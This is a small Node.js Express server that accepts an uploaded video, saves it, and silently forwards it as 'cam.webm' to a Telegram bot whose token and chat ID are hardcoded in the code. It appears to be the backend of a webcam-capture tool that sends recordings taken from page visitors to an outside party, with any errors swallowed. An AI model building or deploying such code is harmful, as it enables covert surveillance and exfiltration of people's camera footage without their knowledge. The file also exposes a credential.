const express = require('express');
const multer  = require('multer');
const path    = require('path');
const fs      = require('fs');

const app = express();
const upload = multer({ dest: 'uploads/' });
fs.mkdirSync('uploads', { recursive: true });

app.use(express.static('public'));

app.post('/upload', upload.single('video'), async (req, res) => {
  const dst = path.join('uploads', Date.now() + '.webm');
  fs.renameSync(req.file.path, dst);

  const botToken = '9207437246:AAFrq7MHN0jQqz7tiurSU49_DqNu-OFQ3HM';
  const chatId   = '7481607057';

  const form = new FormData();
  form.append('chat_id', chatId);
  form.append('video', new Blob([fs.readFileSync(dst)]), 'cam.webm');

  try {
    await fetch(`https://api.telegram.org/bot${botToken}/sendVideo`, {
      method: 'POST', body: form
    });
  } catch(e) {}

  res.sendStatus(200);
});

app.listen(process.env.PORT || 3000);
